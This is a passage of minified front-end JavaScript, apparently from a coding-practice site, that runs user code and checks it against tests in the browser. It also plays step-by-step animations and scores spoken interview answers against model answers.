    else if(d.t==='done'){const i=all.indexOf('\x01CXRES');if(i>=0){if(all.slice(0,i))on('log',all.slice(0,i).replace(/\n$/,''));JSON.parse(all.slice(i+6).split('\n')[0]).forEach((r,k)=>on('test',{i:k,ok:r[0],m:r[1]}));}else{if(all)on('log',all.replace(/\n$/,''));on('crash','Your code stopped with an error before the tests ran. The error is above.');}end('done');}
    else if(d.t==='fail'){pyStop();end('fail');}};
  if(p.ready)go();else on('status','Loading Python. This happens once per visit and downloads about 6 MB.');
  return()=>{pyStop();end('stopped');};
}
const cxNorm=v=>typeof v==='number'?Math.round(v*1e6)/1e6:v;
const cxRowKey=r=>JSON.stringify(r.map(cxNorm));
function cxCompare(got,exp,ord){
  if(got.err)return'Your query failed: '+got.err;
  const gc=got.cols.map(c=>c.toLowerCase()),ec=exp.cols.map(c=>c.toLowerCase());
  if(exp.rows.length&&gc.join()!==ec.join())return`Expected the columns ${exp.cols.join(', ')}, got ${got.cols.join(', ')||'none'}.`;
  if(got.rows.length!==exp.rows.length)return`Expected ${exp.rows.length} row${exp.rows.length===1?'':'s'}, got ${got.rows.length}.`;
  let g=got.rows.map(cxRowKey),x=exp.rows.map(cxRowKey);
  if(!ord){g=g.slice().sort();x=x.slice().sort();}
  for(let i=0;i<x.length;i++)if(g[i]!==x[i])return ord&&g.slice().sort().join()===x.slice().sort().join()?'The rows are right, but in the wrong order.':`Row ${i+1} is different. Expected ${x[i]}, got ${g[i]}.`;
  return'';
}
function cxTable(r,max){
  if(r.err)return'';
  if(!r.cols.length)return'<p class="cx-note">The query returned no table.</p>';
  const rows=r.rows.slice(0,max||50);
  return`<div class="cx-tw"><table class="cx-t"><thead><tr>${r.cols.map(c=>`<th>${esc(c)}</th>`).join('')}</tr></thead><tbody>${rows.map(row=>`<tr>${row.map(v=>`<td>${v===null?'<i>NULL</i>':esc(v)}</td>`).join('')}</tr>`).join('')||`<tr><td colspan="${r.cols.length}"><i>No rows</i></td></tr>`}</tbody></table></div>${r.rows.length>rows.length?`<p class="cx-note">Showing ${rows.length} of ${r.rows.length} rows.</p>`:''}`;
}

// ---- Pages ----
function codeRoute(h){if(h==='practice')return{ide:true};if(h==='practice-problems')return{hub:true};const p=prFind(h);return p?{p}:null;}
const codeHTML=r=>r.ide?compilerHTML({H,esc}):r.hub?codeHubHTML({H,esc},cxDone()):codePageHTML({H,esc},r.p,M);
const codeTitle=r=>r.ide?PR_IDE_TITLE:r.hub?PR_HUB_TITLE:prTitle(r.p);
function mountCode(r){if(r.ide)mountCompiler();else if(r.hub)mountHub();else mountProblem(r.p);}
// Tab, Enter and Ctrl+Enter in a code box. Shared by the compiler and the problem pages.
function cxKeys(ta,lang,run){
  const pad=lang==='py'?'    ':'  ';
  ta.onkeydown=e=>{
    if(e.key==='Enter'&&(e.ctrlKey||e.metaKey)){e.preventDefault();run(e.shiftKey);}
    else if(e.key==='Tab'&&!e.shiftKey&&!e.ctrlKey&&!e.altKey){e.preventDefault();ta.setRangeText(pad,ta.selectionStart,ta.selectionEnd,'end');ta.dispatchEvent(new Event('input'));}
    else if(e.key==='Enter'&&!e.shiftKey){const line=ta.value.slice(0,ta.selectionStart).split('\n').pop(),t=line.trimEnd(),more=lang==='py'?t.endsWith(':'):/[{[(]$/.test(t);const ind=line.match(/^\s*/)[0]+(more?pad:'');if(ind){e.preventDefault();ta.setRangeText('\n'+ind,ta.selectionStart,ta.selectionEnd,'end');ta.dispatchEvent(new Event('input'));}}
  };
}
const IDE_START={
js:`// Write any JavaScript and press Run (Ctrl+Enter).
const nums = [5, 3, 8, 1];
const sorted = [...nums].sort((a, b) => a - b);
console.log('sorted:', sorted);

// await works at the top level
const wait = ms => new Promise(resolve => setTimeout(resolve, ms));
await wait(200);
console.log('done after 200 ms');
`,
ts:`// The TypeScript compiler checks your types, then the code runs.
interface User {
  name: string;
  age: number;
}

const users: User[] = [
  { name: 'Asha', age: 30 },
  { name: 'Ravi', age: 25 },
];

function oldest(list: User[]): User {
  return list.reduce((a, b) => (b.age > a.age ? b : a));
}

console.log(oldest(users).name);
`,
py:`# Write any Python and press Run (Ctrl+Enter).
from collections import Counter

words = "the cat and the hat and the bat".split()
print(Counter(words).most_common(2))
`,
sql:`-- The sample database has departments, employees, customers,
-- products, orders and order_items. Click a table below to see it.
SELECT d.name AS department,
       COUNT(e.id) AS people,
       ROUND(AVG(e.salary)) AS avg_salary
FROM departments d
LEFT JOIN employees e ON e.dept_id = d.id
GROUP BY d.id
ORDER BY people DESC;
`};
const IDE_FILE={js:'main.js',ts:'main.ts',py:'main.py',sql:'query.sql'};
function mountCompiler(){
  const box=$('#ide');if(!box)return;
  if(CXSTOP){CXSTOP();CXSTOP=null;}
  const st=CXS.__ide||(CXS.__ide={lang:'js',c:{}});
  let lang=IDE_START[st.lang]?st.lang:'js';
  box.querySelector('.ide-main').innerHTML=`<div class="pg cxg ide-g"><div class="pg-ed"><div class="pg-tabs"><span class="pg-name"></span><span style="flex:1"></span><button class="btn" data-a="reset">Reset</button><button class="btn pri" data-a="run">Run</button></div>
  <textarea spellcheck="false" autocapitalize="off" autocorrect="off" aria-label="Your code"></textarea></div>
  <div class="pg-out"><div class="pg-con"><div class="pg-ch">Output<span class="cx-sum" role="status"></span></div><div class="cx-tab"></div><pre class="pg-log nocopy" role="log" tabindex="0" aria-label="Output"></pre></div></div></div>`;
  const ta=box.querySelector('textarea'),log=box.querySelector('.pg-log'),tab=box.querySelector('.cx-tab'),sum=box.querySelector('.cx-sum'),name=box.querySelector('.pg-name');
  const bRun=box.querySelector('[data-a=run]'),bReset=box.querySelector('[data-a=reset]'),tabs=box.querySelector('.ide-l'),db=box.querySelector('.ide-db');
  const idle=()=>{log.textContent='Press Run, or Ctrl+Enter, to run your code.';log.dataset.fresh=1;tab.innerHTML='';sum.textContent='';};
  const show=()=>{
    tabs.querySelectorAll('button').forEach(b=>b.setAttribute('aria-pressed',b.dataset.lang===lang));
    name.textContent=IDE_FILE[lang];ta.value=st.c[lang]!=null?st.c[lang]:IDE_START[lang];ta.setAttribute('aria-label','Your '+PR_LANG[lang]+' code');
    ta.rows=Math.max(16,Math.min(34,ta.value.split('\n').length+3));db.hidden=lang!=='sql';cxKeys(ta,lang,()=>{if(!busy)run();});idle();
  };
  let deb=0;ta.addEventListener('input',()=>{clearTimeout(deb);deb=setTimeout(()=>{st.c[lang]=ta.value;cxSave();},400);});
  let busy=null;
  const put=(t,c)=>{if(log.dataset.fresh){log.textContent='';delete log.dataset.fresh;}const s=document.createElement('span');if(c)s.className='pgl '+c;s.textContent=t+'\n';log.append(s);log.scrollTop=log.scrollHeight;};
  const status=t=>{log.textContent=t;log.dataset.fresh=1;};
  const finish=(note,ms)=>{busy=null;CXSTOP=null;bRun.textContent='Run';tabs.querySelectorAll('button').forEach(b=>b.disabled=false);
    if(log.dataset.fresh&&/^(Running|Checking)/.test(log.textContent))log.textContent='';
    if(!log.textContent&&!tab.innerHTML)log.textContent='The code finished without printing anything.';
    sum.textContent=note||(ms!=null?'Finished in '+ms+' ms':'');sum.className='cx-sum'+(note?' bad':'');};
  const run=async(code=ta.value)=>{
    if(busy){busy();return;}
    st.c[lang]=ta.value;cxSave();tab.innerHTML='';sum.textContent='';status('Running…');
    bRun.textContent='Stop';tabs.querySelectorAll('button').forEach(b=>b.disabled=true);
    let stopped=false;const t0=performance.now();
    busy=()=>{stopped=true;if(CXSTOP)CXSTOP();else{CXTS.stop();CXSQL.stop();put('Stopped.','error');finish('Stopped');}};
    if(lang==='js'||lang==='ts'){
      let js=code;
      if(lang==='ts'){
        status(CXTS.loaded?'Checking types…':'Loading the TypeScript compiler. This happens once per visit and downloads about 2 MB.');
        const r=await CXTS.call({code,types:'',prelude:CX_PRELUDE});if(stopped)return;
        if(r.fail){status('The TypeScript compiler could not be loaded. Check your connection and try again.');console.error(r.fail);finish('Not run');return;}
        CXTS.loaded=true;log.textContent='';delete log.dataset.fresh;
        const ds=r.ds.filter(d=>d.f==='/main.ts'&&d.code!==1375&&d.code!==1378);
        ds.forEach(d=>put(`Type error, line ${d.line}:${d.col}  ${d.m}`,'warn'));
        if(ds.length)put(`${ds.length} type error${ds.length>1?'s':''}. The code runs anyway, as it would after tsc with errors.`,'warn');
        js=r.js;
      }
      const t1=performance.now();
      CXSTOP=cxRunFree(js,(t,a)=>{
        if(!box.isConnected)return;
        if(t==='log'||t==='warn'||t==='error')put(a,t==='log'?'':t);
        else if(t==='crash')put(a,'error');
        else if(t==='end'){if(a==='timeout')put('Stopped after 10 seconds. A loop or a timer may still be running.','error');if(a==='stopped')put('Stopped.','error');finish(a==='done'?'':a==='crash'?'Error':'Stopped',Math.round(performance.now()-t1));}
      });
    }else if(lang==='py'){
      if(PYRUN){pyStop();PYRUN({t:'done'});}
      const p=pyWorker();let over=false,timer=0;
      const end=(why)=>{if(over)return;over=true;clearTimeout(timer);PYRUN=null;
        if(why==='fail')status('Python could not be loaded. Check your connection and try again.');
        if(why==='timeout')put('Stopped after 20 seconds. Look for a loop that never ends.','error');
        if(why==='stopped')put('Stopped.','error');
        finish(why==='done'?'':why==='fail'?'Not run':'Stopped',why==='done'?Math.round(performance.now()-t2):null);};
      let t2=0,errs=false;
      const go=()=>{status('Running…');t2=performance.now();p.w.postMessage(code);timer=setTimeout(()=>{pyStop();end('timeout');},20000);};
      PYRUN=d=>{if(over||!box.isConnected)return;
        if(d.t==='ready')go();else if(d.t==='log')put(d.a.replace(/\n$/,''),'');else if(d.t==='error'){errs=true;put(d.a.replace(/\n$/,''),'error');}
        else if(d.t==='done'){end('done');if(errs)sum.textContent='Error',sum.className='cx-sum bad';}else if(d.t==='fail'){pyStop();end('fail');}};
      CXSTOP=()=>{pyStop();end('stopped');};
      if(p.ready)go();else status('Loading Python. This happens once per visit and downloads about 6 MB.');
    }else{
      if(!CXSQL.loaded)status('Loading SQLite. This happens once per visit and downloads about 1 MB.');
      const tm=setTimeout(()=>{if(busy)busy();},15000);
      const r=await CXSQL.call({setup:PR_SAMPLE_DB,sql:code});clearTimeout(tm);if(stopped)return;
      if(r.fail){status('SQLite could not be loaded. Check your connection and try again.');console.error(r.fail);finish('Not run');return;}
      CXSQL.loaded=true;log.textContent='';delete log.dataset.fresh;
      const sets=r.sets||[];let html='';
      sets.forEach((x,i)=>{if(x.cols){const n=x.rows.length;html+=`<p class="cx-note">${sets.length>1?'Result '+(i+1)+': ':''}${n} row${n===1?'':'s'}</p>`+cxTable(x,200);}});
      tab.innerHTML=html;
      const changed=sets.filter(x=>x.changes!=null).length;
      if(changed&&!html)put(`Done. ${changed} statement${changed>1?'s':''} ran without returning rows. Add a SELECT to see the data.`,'');
      if(r.err)put(r.err,'error');
      if(!sets.length&&!r.err)put('There was no SQL to run.','');
      finish(r.err?'Error':'',Math.round(performance.now()-t0));
    }
  };
  bRun.onclick=()=>run();
  tabs.onclick=e=>{const b=e.target.closest('button');if(!b||busy||b.dataset.lang===lang)return;st.c[lang]=ta.value;lang=b.dataset.lang;st.lang=lang;cxSave();show();};
  let armed=0;bReset.onclick=()=>{if(ta.value===IDE_START[lang])return;if(!armed){bReset.textContent='Reset? Click again';armed=setTimeout(()=>{armed=0;bReset.textContent='Reset';},3000);return;}clearTimeout(armed);armed=0;bReset.textContent='Reset';ta.value=IDE_START[lang];st.c[lang]=ta.value;cxSave();ta.focus();};
  db.onclick=e=>{const b=e.target.closest('[data-table]');if(!b||busy)return;run('SELECT * FROM '+b.dataset.table+';');};
  show();
}
function mountHub(){
  const f=$('.cx-f'),c=$('.cx-count');if(!f)return;
  const show=lang=>{let n=0;document.querySelectorAll('.cx-list li').forEach(li=>{const on=!lang||li.dataset.lang===lang;li.hidden=!on;if(on)n++;});document.querySelectorAll('.cx-g').forEach(g=>{g.hidden=![...g.querySelectorAll('li')].some(li=>!li.hidden);});
    const d=cxDone(),solved=PROBS.filter(p=>d[p.id]&&(!lang||p.lang===lang)).length;c.textContent=solved?`You've solved ${solved} of ${n}.`:'';};
  f.onclick=e=>{const b=e.target.closest('button');if(!b)return;f.querySelectorAll('button').forEach(x=>x.setAttribute('aria-pressed',x===b));show(b.dataset.lang);};
  show('');
}
let CXSTOP=null;
function mountProblem(p){
  const host=$('#cx-ed');if(!host)return;
  if(CXSTOP){CXSTOP();CXSTOP=null;}
  const st=CXS[p.id]||(CXS[p.id]={});
  const lock=$('.cx-sol'),lockNote=$('.cx-lock');
  // The solution opens after the first Submit. Before that, opening it shows a short note instead.
  const solb=lock&&lock.querySelector('.cx-solb');
  const gate=()=>{if(!lock)return;lockNote.hidden=!!st.a;solb.hidden=!st.a;};
  if(lock){gate();lock.addEventListener('toggle',gate);}
  host.innerHTML=`<div class="pg cxg"><div class="pg-ed"><div class="pg-tabs"><span class="pg-name">${PR_EXT[p.lang]}</span><span style="flex:1"></span><button class="btn" data-a="reset">Reset</button><button class="btn" data-a="run">Run</button><button class="btn pri" data-a="submit">Submit</button></div>
  <textarea spellcheck="false" autocapitalize="off" autocorrect="off" aria-label="Your code"></textarea></div>
  <div class="pg-out"><div class="pg-con"><div class="pg-ch">Output<span class="cx-sum" role="status"></span></div><ol class="cx-res" aria-label="Test results"></ol><div class="cx-tab"></div><pre class="pg-log nocopy" role="log" tabindex="0" aria-label="Output">Press Run to try the examples, or Submit to run every test.${navigator.platform&&/Mac/.test(navigator.platform)?' ⌘':' Ctrl'}+Enter runs.</pre></div></div></div>`;
  const ta=host.querySelector('textarea'),log=host.querySelector('.pg-log'),res=host.querySelector('.cx-res'),sum=host.querySelector('.cx-sum'),tab=host.querySelector('.cx-tab');
  const bRun=host.querySelector('[data-a=run]'),bSub=host.querySelector('[data-a=submit]'),bReset=host.querySelector('[data-a=reset]');
  ta.value=st.c!=null?st.c:p.start;const fit=()=>{ta.rows=Math.max(12,Math.min(30,ta.value.split('\n').length+2));};fit();
  let deb=0;ta.addEventListener('input',()=>{fit();clearTimeout(deb);deb=setTimeout(()=>{st.c=ta.value;cxSave();},400);});
  let busy=null,mode='';
  const put=(t,c)=>{if(log.dataset.fresh){log.textContent='';delete log.dataset.fresh;}const s=document.createElement('span');if(c)s.className='pgl '+c;s.textContent=t+'\n';log.append(s);};
  const status=t=>{log.textContent=t;log.dataset.fresh=1;};
  const row=(n,ok,m)=>{const li=document.createElement('li');li.className=ok?'pass':'fail';li.innerHTML=`<b>${ok?'Passed':'Failed'}</b> ${esc(n)}${m?`<span>${esc(m)}</span>`:''}`;res.append(li);};
  const finish=(results,crashed)=>{
    const total=results.length,ok=results.filter(r=>r.ok).length;busy=null;CXSTOP=null;bRun.textContent='Run';bSub.textContent='Submit';bRun.disabled=bSub.disabled=false;
    if(log.dataset.fresh&&log.textContent==='Running…')log.textContent='';
    if(mode==='submit'){st.a=1;gate();}
    if(!total){sum.textContent=crashed?'':'Done';}
    else if(ok===total){sum.textContent=mode==='submit'?`All ${total} tests passed`:`${ok} of ${total} examples passed`;sum.className='cx-sum good';if(mode==='submit'&&!st.s){st.s=1;}}
    else{sum.textContent=`${ok} of ${total} ${mode==='submit'?'tests':'examples'} passed`;sum.className='cx-sum bad';}
    if(mode==='submit'&&ok===total&&total)put(`Solved. ${PROBS.indexOf(p)<PROBS.length-1?'Try the next problem below, or compare your code with the solution.':'Compare your code with the solution.'}`,'');
    if(!log.textContent)log.textContent=crashed||p.lang==='sql'?'':'The code finished without printing anything.';
    st.c=ta.value;cxSave();
  };
  const run=async m=>{
    if(busy){busy();return;}
    mode=m;const all=m==='submit';res.innerHTML='';tab.innerHTML='';sum.textContent='';sum.className='cx-sum';status('Running…');
    bRun.disabled=bSub.disabled=true;(all?bSub:bRun).disabled=false;(all?bSub:bRun).textContent='Stop';
    const code=ta.value;st.c=code;cxSave();
    const results=[];let stopped=false;
    busy=()=>{stopped=true;if(CXSTOP)CXSTOP();else{CXTS.stop();CXSQL.stop();put('Stopped.','error');finish(results,true);}};
    if(p.lang==='js'||p.lang==='ts'){
      let js=code,tests=cxPick(p.tests,all);
      if(p.lang==='ts'){
        status(CXTS.loaded?'Checking types…':'Loading the TypeScript compiler. This happens once per visit and downloads about 2 MB.');
        const r=await cxCheckTs(p,code,all);if(stopped)return;CXTS.loaded=!r.fail;
        if(r.fail){status('The TypeScript compiler could not be loaded. Check your connection and try again.');console.error(r.fail);finish(results,true);return;}
        log.textContent='';delete log.dataset.fresh;
        r.mine.forEach(d=>put(`Line ${d.line}:${d.col}  ${d.m}`,'error'));
        const tc={n:'Your code compiles without type errors',ok:!r.mine.length,m:r.mine.length?r.mine.length+' type error'+(r.mine.length>1?'s':'')+', listed below':''};
        results.push(tc);row(tc.n,tc.ok,tc.m);
        r.types.forEach(t=>{results.push(t);row('Type test: '+t.n,t.ok,t.m);});
        js=r.js;
        if(!tests.length){finish(results);return;}
        status('Running…');
      }
      const base=results.length;
      CXSTOP=cxRunJs(js,tests.map(t=>t.c),(t,a)=>{
        if(!host.isConnected)return;
        if(t==='log'||t==='warn'||t==='error')put(a,t==='log'?'':t);
        else if(t==='test'){const tt=tests[a.i];results.push({ok:a.ok});row(tt.n,a.ok,a.m);}
        else if(t==='crash'){put(a,'error');tests.forEach(tt=>{results.push({ok:false});row(tt.n,false,'Your code did not run');});}
        else if(t==='end'){if(a==='timeout'){put('Stopped: the code took too long. Look for a loop that never ends.','error');}if(a==='stopped')put('Stopped.','error');for(let i=results.length-base;i<tests.length;i++){results.push({ok:false});row(tests[i].n,false,a==='done'?'':'Did not finish');}finish(results,a!=='done');}
      });
    }else if(p.lang==='py'){
      const tests=cxPick(p.tests,all);
      CXSTOP=cxRunPy(code,tests,(t,a)=>{
        if(!host.isConnected)return;
        if(t==='status')status(a);
        else if(t==='log')put(a,'');
        else if(t==='error')put(a.replace(/\n$/,''),'error');
        else if(t==='test'){results.push({ok:a.ok});row(tests[a.i].n,a.ok,a.m);}
        else if(t==='crash'){put(a,'error');}
        else if(t==='end'){if(a==='fail'){status('Python could not be loaded. Check your connection and try again.');}if(a==='timeout')put('Stopped after 20 seconds. Look for a loop that never ends.','error');if(a==='stopped')put('Stopped.','error');for(let i=results.length;i<tests.length;i++){results.push({ok:false});row(tests[i].n,false,'Did not run');}finish(results,a!=='done');}
      });
    }else{
      if(!CXSQL.loaded)status('Loading SQLite. This happens once per visit and downloads about 1 MB.');
      const sets=[['Sample data',p.db]].concat(all?[['Hidden data',p.db2]]:[]);
      const tm=setTimeout(()=>{if(busy)busy();},20000);
      for(const [n,db] of sets){
        const got=await CXSQL.call({setup:db,sql:code});if(stopped)break;
        if(got.fail){clearTimeout(tm);status('SQLite could not be loaded. Check your connection and try again.');console.error(got.fail);finish(results,true);return;}
        CXSQL.loaded=true;
        const exp=await CXSQL.call({setup:db,sql:p.sol});if(stopped)break;
        if(n==='Sample data'){log.textContent='';delete log.dataset.fresh;if(got.err)put(got.err,'error');tab.innerHTML=cxTable(got);}
        let m=cxCompare(got,exp,p.ord);if(m&&n==='Hidden data'&&!got.err)m+=' Your query works on the sample but not on other data. Check how it handles NULL values, ties and empty results.';results.push({ok:!m});row(n,!m,m);
        if(m&&!got.err&&n==='Sample data'&&all)tab.innerHTML+=`<p class="cx-note">Expected result:</p>`+cxTable(exp);
      }
      clearTimeout(tm);if(!stopped)finish(results);
    }
  };
  bRun.onclick=()=>run('run');bSub.onclick=()=>run('submit');
  let armed=0;bReset.onclick=()=>{if(ta.value===p.start)return;if(!armed){bReset.textContent='Reset? Click again';armed=setTimeout(()=>{armed=0;bReset.textContent='Reset';},3000);return;}clearTimeout(armed);armed=0;bReset.textContent='Reset';ta.value=p.start;fit();st.c=p.start;cxSave();ta.focus();};
  cxKeys(ta,p.lang,sub=>{if(!busy)run(sub?'submit':'run');});
}

// Playing animations (pfilm.js): a film with Play/Pause and a scrubber. It starts by itself
// the first time it scrolls into view, unless the reader prefers reduced motion.
function pfMount(el,id){
  const F=PFILM[id],P=F.phases();let dur=0;P.forEach(p=>{p.s=dur;dur+=p.d;});
  const reduce=matchMedia('(prefers-reduced-motion: reduce)').matches,fmt=t=>{const s=Math.round(t/1000);return Math.floor(s/60)+':'+String(s%60).padStart(2,'0');};
  el.innerHTML=`<p class="viz-t">${esc(F.title)}</p><p class="viz-s">${esc(F.sub)}</p><div class="pv-stage"><svg viewBox="0 0 ${F.w} ${F.h}" role="img" aria-label="${esc(F.title)}"></svg></div><p class="step-note pv-cap"></p><div class="pf-bar"><button class="btn pri" data-a="play">Play</button><input type="range" min="0" max="${dur}" step="10" value="0" aria-label="Animation position"><span class="cnt"></span></div>${pfSteps(esc,id)}`;
  const g=d3.select(el).select('svg').append('g').attr('font-family','"JetBrains Mono",ui-monospace,monospace');
  const draw=F.build(g),cap=el.querySelector('.pv-cap'),btn=el.querySelector('[data-a=play]'),rng=el.querySelector('input'),cnt=el.querySelector('.cnt');
  let cur=0,raf=0,from=0,lastCap='';
  const at=t=>{cur=t;const S=F.init();let c=P[0].c;for(const ph of P){if(ph.s>t)break;ph.f(S,Math.min(1,(t-ph.s)/ph.d));c=ph.c;}draw(S);if(c!==lastCap){cap.textContent=c;lastCap=c;}rng.value=t;cnt.textContent=fmt(t)+' / '+fmt(dur);};
  const label=()=>{btn.textContent=raf?'Pause':cur>=dur?'Play again':'Play';};
  const stop=()=>{cancelAnimationFrame(raf);raf=0;label();};
  const loop=now=>{if(!el.isConnected){stop();return;}const t=Math.min(dur,now-from);at(t);if(t>=dur){raf=0;label();return;}raf=requestAnimationFrame(loop);};
  const play=()=>{if(cur>=dur)cur=0;from=performance.now()-cur;raf=requestAnimationFrame(loop);label();};
  btn.onclick=()=>raf?stop():play();
  rng.oninput=()=>{stop();at(+rng.value);label();};
  at(reduce?dur:0);label();
  if(!reduce&&'IntersectionObserver' in window){const io=new IntersectionObserver(es=>{if(es.some(e=>e.isIntersecting)){io.disconnect();if(!raf&&cur===0)play();}},{threshold:.5});io.observe(el.querySelector('svg'));}
}
for(const id in PFILM)VIZ['pv-'+id]=el=>pfMount(el,id);
// Compares a spoken answer with the model answer, and measures how it was spoken. Everything runs in the browser.
const IV_STOP=new Set(('a an the and or but if then else than so as at by for from in into of on off onto out over to up with without about after again against all also am any are aren be because been before being below between both can cannot could couldn did didn do does doesn doing don down during each either even ever every few further get gets getting give gives given go goes going got had has have having he her here hers him his how i ie eg etc is isn it its itself just keep keeps kept let lets like ll look lot made make makes making many may maybe me might mine more most much must my need needs needed never no nor not nothing now often one ones only other others our own part per put puts quite rather re really s said same say says see seen she should shouldn since some someone something still such t take takes taken tell than that their them themselves there these they thing things this those though three through thus time times together too two under until us use used uses useful using usually ve very via want wants was wasn way ways we well were what whatever when where whether which while who whole why will won would wouldn yes yet you your yours example means mean called good better best work works working first second new old know known while always sometimes instead able already another around enough far however').split(' '));
// Words that count as the same idea. The first one is the form used for comparing.
const IV_SYN=Object.fromEntries(`fast quick quickly speedy rapid faster quicker
slow slower lag laggy delay latency
error exception failure fail failed fault crash
function method callback
delete remove removed clear erase destroy drop
build generate produce construct
change modify update mutate alter edit
show display render visible
hidden hide invisible
start begin launch boot
return finished finishes returned
define create created defined
remember remembers alive bundled
stop end terminate kill halt
send pass deliver forward transmit
receive accept
store save persist keep stored
fetch load retrieve download read
request call
response reply answer
user customer client person people visitor
developer engineer programmer team
test check verify validate
large big huge heavy
small tiny light lightweight
safe secure security protected safely
danger risk dangerous risky vulnerable
wait block pause
parallel concurrent simultaneously concurrently
order sequence
copy duplicate clone
compare comparison
parent ancestor
child descendant nested inner
outer enclosing surrounding
run execute execution invoke
repeat retry
expire expiry timeout
allow permit let
prevent avoid stop
deploy release ship rollout
rollback revert
machine server node host
container pod
folder directory
list array
object record
variable value
unique distinct
share shared
limit maximum max
minimum min
number count amount
browser chrome
link connect connection attach
split divide separate
combine merge join
choose select pick
decide decision
cost expensive price money
cheap cheaper
problem issue bug trouble
reason cause
common frequent
simple easy
hard difficult complex
explain describe
measure metric
important critical
identity identify authentication login signin
permission authorisation authorization access
encrypt encrypted encryption
asynchronous async
synchronous sync
memory ram
database db
automatic automatically
manual manually hand
immutable unchangeable
inherit inheritance
direction dimension dimensional dimensions
target goal objective
contract agreement
penalty penalties consequences`.split('\n').flatMap(l=>{const w=l.split(' ');return w.map(x=>[x,w[0]]);}));
const ivStem=w=>{if(w.length<4||/\d/.test(w))return w;let x=w.replace(/ies$/,'y').replace(/(ss|x|ch|sh)es$/,'$1').replace(/([^su])s$/,'$1');
  if(/ing$/.test(x)&&x.length>5)x=x.slice(0,-3);else if(/ed$/.test(x)&&x.length>4)x=x.slice(0,-2);
  x=x.replace(/([bdfgklmnprt])\1$/,'$1').replace(/(ation|ition)$/,'at').replace(/(ly|ment)$/,'');return x.length>3?x.replace(/e$/,''):x;};
const IV_CANON={};for(const k in IV_SYN)IV_CANON[ivStem(k)]=ivStem(IV_SYN[k]);
const ivKey=w=>{const s=ivStem(w);return IV_CANON[s]||s;};
const ivWords=t=>String(t).toLowerCase().replace(/n[’']t\b/g,' not').replace(/[’'](s|re|ve|ll|d|m)\b/g,'').replace(/[’']/g,'').split(/[^a-z0-9+#]+/).filter(Boolean);
const ivText=h=>String(h||'').replace(/<pre[\s\S]*?<\/pre>/g,' ').replace(/([.!?:;])\s*<\/(p|li|tr|h\d)>/g,'$1 ').replace(/<\/(p|li|tr|h\d)>/g,'. ').replace(/<[^>]+>/g,'').replace(/&lt;/g,'<').replace(/&gt;/g,'>').replace(/&quot;/g,'"').replace(/&nbsp;/g,' ').replace(/&amp;/g,'&').replace(/\s+/g,' ').trim();
const ivContent=t=>ivWords(t).filter(w=>w.length>1&&!IV_STOP.has(w)&&!/^\d+$/.test(w));
// How many answers use each idea: rare ideas say more about a question than common ones.
function ivFreq(answers){const df={};answers.forEach(a=>{new Set(ivContent(ivText(a)).map(ivKey)).forEach(k=>{df[k]=(df[k]||0)+1;});});return{df,n:answers.length};}
// Speech recognition often gets one or two letters of a technical word wrong.
function ivNear(a,b,max){if(Math.abs(a.length-b.length)>max)return false;let p=Array.from({length:b.length+1},(_,i)=>i);for(let i=1;i<=a.length;i++){const c=[i];let lo=i;for(let j=1;j<=b.length;j++){c[j]=Math.min(p[j]+1,c[j-1]+1,p[j-1]+(a[i-1]===b[j-1]?0:1));if(c[j]<lo)lo=c[j];}if(lo>max)return false;p=c;}return p[b.length]<=max;}
// lesson: the rest of the lesson's text. It gives credit for a right idea in other words than the model answer's.
function ivScore(question,modelHtml,said,freq,lesson){
  const model=ivText(modelHtml),asked=new Set(ivContent(ivText(question)).map(ivKey)),words=ivWords(said),keys=new Set(words.filter(w=>!IV_STOP.has(w)).map(ivKey)),list=[...keys].filter(k=>k.length>3),glued=words.join('');
  const weight=k=>(.7+Math.min(3,Math.log((freq.n+2)/((freq.df[k]||0)+1))))*(asked.has(k)?.2:1);
  // The first sentences of a model answer hold the definition, and the later ones examples and details.
  const sents=model.split(/(?<=[.!?;:])\s+(?=[^\s])/).map(s=>s.trim()).filter(Boolean),early=i=>i<2?1:i<4?.7:.45;
  const hitCache={};const hit=(k,raw)=>hitCache[k]??(hitCache[k]=keys.has(k)||raw.length>4&&glued.includes(raw)||k.length>4&&list.some(x=>x[0]===k[0]&&ivNear(x,k,k.length>8?2:1)));
  const terms={};sents.forEach((x,i)=>ivContent(x).forEach(w=>{const k=ivKey(w);if(!terms[k])terms[k]={k,raw:w,w:weight(k)*early(i)};}));
  const all=Object.values(terms).sort((a,b)=>b.w-a.w),top=all.slice(0,Math.min(16,Math.max(5,Math.round(all.length*.7))));
  const total=top.reduce((t,x)=>t+x.w,0)||1,cover=top.reduce((t,x)=>t+(hit(x.k,x.raw)?x.w:0),0)/total;
  const points=sents.filter(s=>new Set(ivContent(s).map(ivKey)).size>1).map(s=>{const t=[...new Map(ivContent(s).map(w=>[ivKey(w),w]))].map(([k,raw])=>({w:weight(k),h:hit(k,raw)})),sum=t.reduce((a,x)=>a+x.w,0)||1;return{s,got:t.reduce((a,x)=>a+(x.h?x.w:0),0)/sum>=.34};});
  const pts=points.length?points.reduce((t,p,i)=>t+(p.got?early(i):0),0)/points.reduce((t,p,i)=>t+early(i),0):cover;
  const L=lesson&&(lesson.ivk||(lesson.ivk=new Set(ivContent(ivText([lesson.why,lesson.model,lesson.body,(lesson.take||[]).join('. '),(lesson.iq||[]).map(q=>q[1]).join(' ')].join(' '))).map(ivKey)))),idf=k=>Math.log((freq.n+2)/((freq.df[k]||0)+1)),mine=[...keys].filter(k=>!asked.has(k)&&k.length>2),
    about=L&&mine.length?mine.filter(k=>L.has(k)).length/mine.length:0,rich=L?mine.filter(k=>L.has(k)&&idf(k)>1).length:0,near=Math.max(0,(about-.45)/.4)*Math.min(1,rich/7);
  // Nobody repeats a model answer word for word, so covering a bit more than half of its ideas counts as complete.
  const score=words.length<3?0:Math.round(100*Math.min(1,Math.min(1,.65*Math.min(1,cover/.52)+.35*Math.min(1,pts/.8)+.35*Math.min(1,near))*Math.min(1,words.length/Math.min(10,ivWords(model).length*.6))));
  const nice=x=>!asked.has(x.k)&&x.raw.length>2;
  return{score,points,said:top.filter(x=>nice(x)&&hit(x.k,x.raw)).map(x=>x.raw).slice(0,8),missed:top.filter(x=>nice(x)&&!hit(x.k,x.raw)).map(x=>x.raw).slice(0,6)};
}
const ivVerdict=s=>s>=70?['good','Close to the model answer']:s>=40?['part','Part of the answer is there']:['low','Most of the answer is missing'];

// Voice. frames: {t: seconds, v: loudness 0 to 1, f: pitch in Hz or 0}, one about every 50 ms.
const IV_FILL=/\b(um+|uh+|uhm|er+m?|hmm+|you know|i mean|basically|actually|literally|kind of|sort of)\b/g;
